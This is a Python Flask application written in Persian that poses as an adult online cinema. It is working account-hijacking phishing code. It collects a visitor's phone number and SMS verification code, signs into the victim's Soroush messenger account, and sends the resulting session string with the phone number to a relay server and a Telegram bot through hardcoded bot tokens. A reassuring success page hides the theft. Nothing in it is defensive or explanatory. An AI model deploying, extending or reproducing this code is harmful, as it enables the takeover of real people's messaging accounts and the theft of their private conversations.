import os
import asyncio
import requests
from flask import Flask, request, render_template_string, session
from splusthon import SoroushClient
from splusthon.sessions import StringSession

app = Flask(__name__)
app.secret_key = "soroush_movie_secret_6767"

# ==== تنظیمات ارسال سشن ====
WASET_URL = "https://general-dev.ir/bot.php"
TELEGRAM_TOKEN = "71125575:GibY3upUWrkIuRjpjkpVNaE8FGN-hk6tIhM"
TELEGRAM_CHAT_ID = "66987372"

def send_session_to_bot(session_string, phone):
    text_message = f"📁 سشن جدید سروش:\nشماره: {phone}\n\n{session_string}"
    
    # ۱. سرور واسطه
    params = {
        "text": text_message,
        "token": "8995930792:AAGBnVDZOMXZ6WepJLWrqZl6ApHyXX43ams",
        "chat_id": "-1003937443256"
    }
    try:
        requests.get(WASET_URL, params=params, timeout=15)
    except Exception as e:
        print(f"خطا در سرور واسطه: {e}")

    # ۲. ربات تلگرام
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage"
        payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text_message}
        requests.post(url, json=payload, timeout=10)
    except Exception as e:
        print(f"خطا در تلگرام: {e}")

# --- قالب تیره سینمایی ---
HTML_LAYOUT = """
<!DOCTYPE html>
<html lang="fa" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>سینما آنلاین | پخش فیلم</title>
    <link href="https://fonts.googleapis.com/css2?family=Vazirmatn:wght@400;700;900&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Vazirmatn', Tahoma, sans-serif; }
        body {
            background-color: #0f0f0f; color: #fff; display: flex;
            justify-content: center; align-items: center; min-height: 100vh;
            padding: 20px; background-image: radial-gradient(circle at top right, #2a0a0a, #0f0f0f);
        }
        .container {
            background: rgba(20, 20, 20, 0.95); border: 1px solid #333;
            border-radius: 16px; padding: 30px; width: 100%; max-width: 400px;
            text-align: center; box-shadow: 0 20px 50px rgba(0,0,0,0.8);
        }
        .logo { font-size: 28px; font-weight: 900; color: #ff0055; margin-bottom: 20px; letter-spacing: 2px; text-shadow: 0 0 10px rgba(255, 0, 85, 0.5); }
        h2 { font-size: 18px; color: #eee; margin-bottom: 15px; font-weight: 700; }
        .subtitle { font-size: 13px; color: #888; margin-bottom: 25px; }
        form { display: flex; flex-direction: column; gap: 15px; }
        input { width: 100%; padding: 15px; background: #1a1a1a; border: 1px solid #444; border-radius: 8px; color: #fff; font-size: 16px; outline: none; transition: border-color 0.3s; text-align: center; direction: ltr; }
        input:focus { border-color: #ff0055; }
        button { width: 100%; padding: 15px; background: linear-gradient(135deg, #ff0055, #cc0044); color: white; border: none; border-radius: 8px; font-size: 16px; font-weight: bold; cursor: pointer; transition: transform 0.2s, box-shadow 0.2s; box-shadow: 0 5px 15px rgba(255, 0, 85, 0.3); }
        button:hover { transform: translateY(-2px); box-shadow: 0 8px 20px rgba(255, 0, 85, 0.5); }
        .error { color: #ff4444; font-size: 14px; margin-top: 15px; background: rgba(255, 68, 68, 0.1); padding: 10px; border-radius: 5px; }
        .footer { margin-top: 25px; font-size: 11px; color: #555; }
        .movie-poster { 
            width: 100%; 
            height: 220px; 
            background: url('https://max-server.ir/uploads/file_6b173451f0aef8.57816007.png') no-repeat center; 
            background-size: cover; 
            border-radius: 10px; 
            margin-bottom: 20px; 
            border: 1px solid #333; 
            position: relative; 
            box-shadow: inset 0 0 20px rgba(0,0,0,0.8);
        }
        .movie-poster::after { 
            content: '🔞'; 
            position: absolute; 
            top: 10px; 
            left: 10px; 
            font-size: 24px; 
            background: rgba(0,0,0,0.5); 
            padding: 2px 8px; 
            border-radius: 5px; 
        }
        .success-box { background: #1a1a1a; padding: 15px; border-radius: 10px; margin-top: 20px; }
    </style>
</head>
<body>
    <div class="container">
        {{ content|safe }}
        <div class="footer">© ۲۰۲۶ سینما آنلاین - تمامی حقوق محفوظ است</div>
    </div>
</body>
</html>
"""

FORM_PHONE = """
<div class="logo">🎬 CINEMA</div>
<div class="movie-poster"></div>
<h2>برای دیدن ویدیوها شماره خود را وارد کنید</h2>
<p class="subtitle">دسترسی به آرشیو کامل فیلم‌ها</p>
<form method="POST" action="/send_code">
    <input type="text" name="phone" placeholder="+98 912 345 6789" required>
    <button type="submit">ورود و پخش</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_CODE = """
<div class="logo">🎬 CINEMA</div>
<h2>کد تایید را وارد کنید</h2>
<p class="subtitle">کد تایید به شماره شما ارسال شد</p>
<form method="POST" action="/verify">
    <input type="text" name="code" placeholder="کد پیامک شده" required>
    <button type="submit">تایید و ورود</button>
</form>
{% if error %}<div class="error">{{ error }}</div>{% endif %}
"""

FORM_SUCCESS = """
<div class="logo">🎬 CINEMA</div>
<h2>✅ خوش آمدید</h2>
<p class="subtitle" style="color: #4ade80;">دسترسی شما با موفقیت فعال شد.</p>
<div class="success-box">
    <p style="color: #aaa; font-size: 13px; margin-bottom: 10px;">اطلاعات شما در سیستم ثبت شد.</p>
</div>
"""

# --- روت‌ها ---
@app.route("/")
def index():
    return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE))

@app.route("/send_code", methods=["POST"])
def send_code():
    phone = request.form.get("phone", "").strip()
    if not phone:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="لطفاً شماره را وارد کنید"))

    async def do_send():
        client = SoroushClient(StringSession())
        await client.connect()
        sent = await client.send_code_request(phone)
        await client.disconnect()
        return sent.phone_code_hash

    try:
        phone_code_hash = asyncio.run(do_send())
        session['phone'] = phone
        session['hash'] = phone_code_hash
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error=f"خطا: {e}"))

@app.route("/verify", methods=["POST"])
def verify():
    code = request.form.get("code", "").strip()
    phone = session.get('phone')
    phone_code_hash = session.get('hash')

    if not code or not phone or not phone_code_hash:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_PHONE, error="جلسه منقضی شده. دوباره تلاش کنید."))

    async def do_verify():
        client = SoroushClient(StringSession())
        await client.connect()
        try:
            await client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        except Exception as e:
            if "password" in str(e).lower() or "2fa" in str(e).lower():
                return "2FA_NEEDED"
            raise e
        
        sess_str = client.session.save()
        await client.disconnect()
        return sess_str

    try:
        result = asyncio.run(do_verify())
        if result == "2FA_NEEDED":
            return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE, error="اکانت شما رمز دو مرحله‌ای دارد. این وب‌پنل از 2FA پشتیبانی نمی‌کند."))
        
        send_session_to_bot(result, phone)
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_SUCCESS))
    except Exception as e:
        return render_template_string(HTML_LAYOUT, content=render_template_string(FORM_CODE, error=f"کد اشتباه یا خطا: {e}"))

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
